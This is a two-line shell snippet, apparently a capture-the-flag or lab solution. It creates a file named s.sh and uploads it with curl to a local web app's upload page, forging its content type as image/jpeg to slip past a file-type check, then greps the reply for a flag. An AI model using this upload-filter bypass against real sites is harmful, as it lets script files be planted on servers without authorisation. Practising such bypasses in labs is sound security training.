
touch s.sh
curl -s -X POST -F "uploaded=@s.sh;type=image/jpeg" -F "Upload=Upload" "localhost:8080/index.php?page=upload" | grep 'flag'